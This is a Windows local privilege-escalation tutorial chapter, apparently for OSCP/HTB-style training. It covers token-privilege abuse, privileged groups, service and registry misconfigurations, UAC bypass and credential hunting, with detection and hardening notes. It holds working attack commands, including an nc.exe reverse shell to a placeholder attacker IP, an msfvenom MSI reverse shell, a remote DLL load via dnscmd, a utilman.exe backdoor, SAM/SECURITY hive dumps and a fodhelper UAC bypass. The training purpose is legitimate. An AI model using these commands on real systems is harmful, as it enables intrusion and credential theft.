---
title: "Windows Privilege Escalation"
description: "Complete Windows local privilege escalation playbook: situational awareness, token privileges (SeImpersonate, SeDebug, SeBackup, SeRestore, SeTakeOwnership, SeLoadDriver), privileged groups, service/ACL/unquoted-path/DLL hijacking, UAC bypass, detection, and exam checklist."
chapter: 5
phase: "Privilege Escalation"
difficulty: "intermediate"
order: 5
tags: ["windows", "privesc", "seimpersonate", "services", "uac", "groups", "dll-hijacking"]
relatedLinks:
  - label: "DLL Hijacking: Three Variants with ProcMon"
    href: "/blog/dll-hijacking/"
  - label: "Windows Processes vs Programs"
    href: "/blog/processes-vs-programs/"
---

## Mental Model

Windows local privilege escalation is rarely a kernel zero-day. It almost always exploits **how the Security Reference Monitor (SRM) evaluates tokens, privileges, and discretionary ACLs**—moving from a low-privilege user token (`Medium IL`) to `NT AUTHORITY\SYSTEM` or a higher-privileged service/domain account.

---

## 1. Situational Awareness & Baseline Enumeration

Run fast native commands before dropping automated scanners:

```cmd
whoami /all                                    # User SID, groups, Integrity Level & token privileges
hostname && systeminfo                         # OS build, hotfixes (KBs), domain, architecture
net users && net localgroup administrators     # Local accounts & admin group members
schtasks /query /fo LIST /v                    # Scheduled tasks & run-as accounts
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
netstat -ano                                   # Listening localhost-only services (internal panels!)
cmdkey /list                                   # Cached Windows Credential Manager entries
```

### Automated Enumeration Suite

```cmd
# WinPEAS: comprehensive host survey (tokens, services, registry, creds, unquoted paths)
.\winPEASx64.exe

# SharpUp (C# port of PowerUp — suitable for in-memory execute-assembly)
.\SharpUp.exe audit

# Seatbelt (OPSEC-oriented host & defensive posture survey)
.\Seatbelt.exe -group=all

# PowerUp (PowerShell)
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"

# Missing-patch correlation (run offline on attacker Linux host against saved systeminfo.txt)
python3 wes.py systeminfo.txt --impact "Elevation of Privilege"
```

---

## 2. Abusing Windows Token Privileges (`whoami /priv`)

Even when a privilege reads **`Disabled`**, if it is *assigned* to your token, any tool can enable it immediately via `AdjustTokenPrivileges` without elevation.

| Privilege | Underlying Mechanism | Impact | Primary Tool / Abuse |
|---|---|---|---|
| **`SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege`** | Allows impersonating a client token connecting to a local RPC/named pipe (DCOM/Print Spooler/Named Pipe) | Direct `SYSTEM` | `GodPotato`, `PrintSpoofer`, `SweetPotato`, `RoguePotato` |
| **`SeDebugPrivilege`** | Bypasses DACL checks when opening non-PPL processes (`OpenProcess`) | Direct `SYSTEM` | Steal `winlogon.exe` token or dump `lsass.exe` |
| **`SeBackupPrivilege`** | Opens files with `FILE_FLAG_BACKUP_SEMANTICS`, bypassing read DACLs | Local/Domain Admin | `reg save hklm\sam`, `diskshadow` + `robocopy /b` for `NTDS.dit` |
| **`SeRestorePrivilege`** | Bypasses write DACLs on any file/registry key | Direct `SYSTEM` | Overwrite service binary or `utilman.exe` |
| **`SeTakeOwnershipPrivilege`** | Grants `WRITE_OWNER` on any object, allowing caller to assign themselves ownership & `FullControl` | Direct `SYSTEM` | `takeown /f` + `icacls /grant` |
| **`SeLoadDriverPrivilege`** | Permits loading kernel-mode drivers (`NtLoadDriver`) | Ring 0 / `SYSTEM` | Load signed vulnerable driver (`Capcom.sys` / BYOVD) |

### Practical Privilege Abuse Commands

```cmd
# 1. SeImpersonatePrivilege — GodPotato (Windows 10/11 & Server 2016–2022)
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\Temp\nc.exe <ATTACKER_IP> 4444 -e cmd.exe"

# PrintSpoofer (Server 2016/2019 & Windows 10)
PrintSpoofer64.exe -i -c powershell.exe

# 2. SeTakeOwnershipPrivilege -> hijack binary
takeown /f "C:\Windows\System32\utilman.exe"
icacls "C:\Windows\System32\utilman.exe" /grant "%USERNAME%":F
copy C:\Windows\System32\cmd.exe C:\Windows\System32\utilman.exe

# 3. SeBackupPrivilege -> dump offline SAM/SYSTEM/SECURITY hives
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive
# Offline parse on Linux:
# impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
```

---

## 3. Abusing Built-In Privileged Groups

| Group | Escalation Path |
|---|---|
| **Backup Operators** | Holds `SeBackupPrivilege` & `SeRestorePrivilege` — read `NTDS.dit` via shadow copy or dump `SAM`/`SYSTEM` |
| **Server Operators** | Can modify service `binPath` and start/stop services on Domain Controllers |
| **Print Operators** | Holds `SeLoadDriverPrivilege` — load a vulnerable driver to reach Ring 0 |
| **DnsAdmins** | Can register a custom DLL loaded by `dns.exe` (`SYSTEM` on DC) |
| **Hyper-V Administrators** | Mount host drives or create VMs/hardlinks to overwrite protected files |
| **Event Log Readers** | Query Security/PowerShell logs (`wevtutil qe Security`) for accidentally logged credentials |

```cmd
# Server Operators: hijack existing service binary path (NOTE the space after binPath=)
sc config VSS binPath= "cmd /c net localgroup administrators <USER> /add"
sc stop VSS && sc start VSS

# DnsAdmins: load arbitrary plugin DLL into dns.exe (SYSTEM on DC)
dnscmd.exe /config /serverlevelplugindll \\<ATTACKER_IP>\share\payload.dll
sc.exe stop dns && sc.exe start dns
```

---

## 4. Vulnerable Services, Unquoted Paths & Registry Misconfigurations

### A. Weak Service Permissions (`SERVICE_CHANGE_CONFIG`)

```cmd
# Enumerate modifiable services with Sysinternals accesschk.exe
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv "%USERNAME%" * /accepteula

# Check a specific service's start/stop & modify rights
sc qc <SERVICE>
sc config <SERVICE> binPath= "C:\Temp\shell.exe"
sc stop <SERVICE> && sc start <SERVICE>
```

### B. Unquoted Service Paths

When `binPath` contains spaces **without surrounding double quotes** (e.g., `C:\Program Files\App Folder\Service.exe`), Windows `CreateProcess` tries each space boundary in order:
1. `C:\Program.exe`
2. `C:\Program Files\App.exe`
3. `C:\Program Files\App Folder\Service.exe`

Check intermediate directory ACLs with `icacls "C:\Program Files\App Folder"`. If writable, drop your binary at the matching path and restart the service (or wait for reboot).

### C. Weak File / `PATH` Permissions & DLL Hijacking

If a `SYSTEM` service executes a binary or loads a missing DLL from a user-writable directory, overwrite the binary or perform **DLL search-order hijacking** (see [DLL Hijacking deep dive](/blog/dll-hijacking/)).

### D. `AlwaysInstallElevated`

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

If **both** return `0x1`, any standard user can execute an arbitrary `.msi` package as `SYSTEM`:

```bash
# Attacker: build MSI reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f msi -o priv.msi
```

```cmd
# Target: silent install runs as SYSTEM
msiexec /quiet /qn /i C:\Temp\priv.msi
```

---

## 5. User Account Control (UAC) Bypass

When a user is in `Administrators` with a **filtered token** (`whoami /groups` shows `Medium Mandatory Level`), UAC gates elevation to `High IL`. Auto-elevating binaries (`fodhelper.exe`, `eventvwr.exe`, `computerdefaults.exe`) trust `HKCU\Software\Classes\ms-settings\Shell\Open\command` before `HKLM`:

```powershell
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value "C:\Temp\shell.exe"
New-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
```

> **OPSEC:** `fodhelper` registry hijacking is heavily signatured by Defender/EDR. Use only inside authorized labs and clean up `HKCU:\Software\Classes\ms-settings` immediately afterward.

---

## 6. Credential Pillaging & Kernel Exploits

- **History & configs:** `(Get-PSReadlineOption).HistorySavePath` (`ConsoleHost_history.txt`), `Unattend.xml`, `sysprep.inf`, IIS `web.config`, `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` (`DefaultPassword`), PuTTY/WinSCP sessions.
- **Named pipes:** `[System.IO.Directory]::GetFiles("\\.\pipe\")` for weak ACLs allowing privileged IPC injection.
- **Kernel exploits:** Treat as a **last resort**—failed exploitation risks BSODs and service disruption.

---

## 7. Mechanics, Limits & Defensive Telemetry

### Token and Privilege Mechanics
Windows access tokens contain a user SID, group SIDs, privileges, integrity level, session ID, and logon type. A process runs with a **primary token**; threads can temporarily use **impersonation tokens** via `ImpersonateLoggedOnUser`/`SetThreadToken`. Privileges are capabilities separate from DACLs: `SeDebugPrivilege` changes how the kernel performs access checks for certain process/thread objects (not a blanket bypass of every object DACL, and not effective against PPL processes). `SeBackupPrivilege`/`SeRestorePrivilege` change file/registry access behavior only when the calling code requests the corresponding access and the privilege is enabled — tools must request `FILE_FLAG_BACKUP_SEMANTICS` or equivalent APIs; simply holding the privilege does not make every copy automatically succeed. `SeTakeOwnershipPrivilege` grants write-owner access, but assigning ownership does not itself grant read/write; an additional ACL change and often a new handle are needed. `SeImpersonatePrivilege` lets a process call `ImpersonateNamedPipeClient`/`CreateProcessWithTokenW` under constraints; token stealing requires a token with sufficient integrity/privileges, and many potato-style exploits depend on specific service/COM/network conditions that patched Windows versions or hardened configurations may not satisfy.

### Service, Registry, and Installation Misconfigurations
- **Service DACLs:** `sc config` succeeds only if the caller has `SERVICE_CHANGE_CONFIG` (or equivalent) on the service. Restarting a service may require start/stop rights; some services cannot be stopped without reboot or have dependencies. Changing `binPath` does not execute code until the service starts (or the system reboots).
- **Unquoted service paths:** the exact search sequence depends on the path string and `CreateProcess` quoting rules; writable intermediate directories are the exploitable condition. Newer Windows still allow unquoted paths; the fix is quoting the path and locking down directory ACLs.
- **`AlwaysInstallElevated`:** both `HKLM` and `HKCU` policy values must be set; this is disabled by default and often blocked by application control. MSI execution is still subject to installer policy and service account context.
- **UAC bypasses:** UAC is an elevation prompt, not a security boundary (`Microsoft` has repeatedly stated this); bypass techniques target auto-elevating binaries or COM interfaces and are sensitive to Windows build and patch level. They generally require the user to already be an administrator with a filtered token. The `fodhelper`/`ms-settings` registry path is well known and heavily monitored; cleanup and lab-only use are essential. Enabling UAC at "Always Notify" raises friction but does not stop every auto-elevation path.
- **Kernel exploits:** matching `systeminfo` hotfixes to exploit databases is suggestive, not proof; versions/build numbers can be backported or missing patches listed incorrectly. Exploits can crash the kernel, trigger BitLocker recovery, or corrupt state; validate in a lab first.

### Detection & Telemetry
Useful signals include service creation/modification (`7045`, `4697`, `4657` registry changes for service keys), process creation with suspicious parent/child relationships (service host spawning `cmd`/`powershell`), unexpected token/privilege use (advanced audit `4672`/`4673`/`4674`), writes to service binaries or `utilman.exe`, and registry changes under `HKCU\Software\Classes\ms-settings` or `CurrentVersion\Policies\System` (UAC). `SeDebugPrivilege` enabled in a non-security process or handle opens against sensitive processes should be correlated with source image/signature. Baseline legitimate administrators and patch tools to reduce noise.

*Limits:* privilege names do not equal exploitability, local enumeration tools generate distinctive process/network activity, and some misconfigurations require a reboot or specific user context to exploit. Report the concrete mechanism (for example, writable service binary path with `SERVICE_CHANGE_CONFIG`) and the verified impact rather than only a tool finding.

---

## 8. Detection, Hardening & Exam Checklist

**Detection & Hardening:**
- Monitor **Event ID `7045` / `4697`** (new/modified services), **Event ID `4672`** (special privileges assigned), and `SeLoadDriverPrivilege` / `SeDebugPrivilege` anomalies.
- Keep `AlwaysInstallElevated` disabled (`0x0`), audit service DACLs and unquoted paths, minimize `DnsAdmins`/`Server Operators`/`Backup Operators` memberships, and set UAC to **Always Notify**.
- Monitor registry changes to auto-elevating binary hijack keys and process creation where `svchost.exe`/service hosts spawn shells; restrict who can write to service directories and use WDAC/application control where feasible.

**HTB / THM / OSCP Exam Checklist:**
1. `whoami /all` — inspect every privilege and group membership.
2. Check PowerShell history, `cmdkey /list`, `Unattend.xml`, and `Winlogon` AutoLogon creds.
3. Audit non-Microsoft services, unquoted paths, and writable `PATH` folders.
4. Check `AlwaysInstallElevated` in both `HKLM` and `HKCU`.
5. Run `WinPEASx64.exe` / `SharpUp.exe` and inspect `netstat -ano` for localhost-only admin panels.
6. Correlate `systeminfo` patches against `wes.py` only after configuration/credential paths are exhausted.

---

## References

- Microsoft Learn — [Privilege Constants (`winnt.h`)](https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants)
- Microsoft Learn — [Sysinternals `AccessChk`](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk)
- MITRE ATT&CK — [T1548: Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/) & [T1574: Hijack Execution Flow](https://attack.mitre.org/techniques/T1574/)
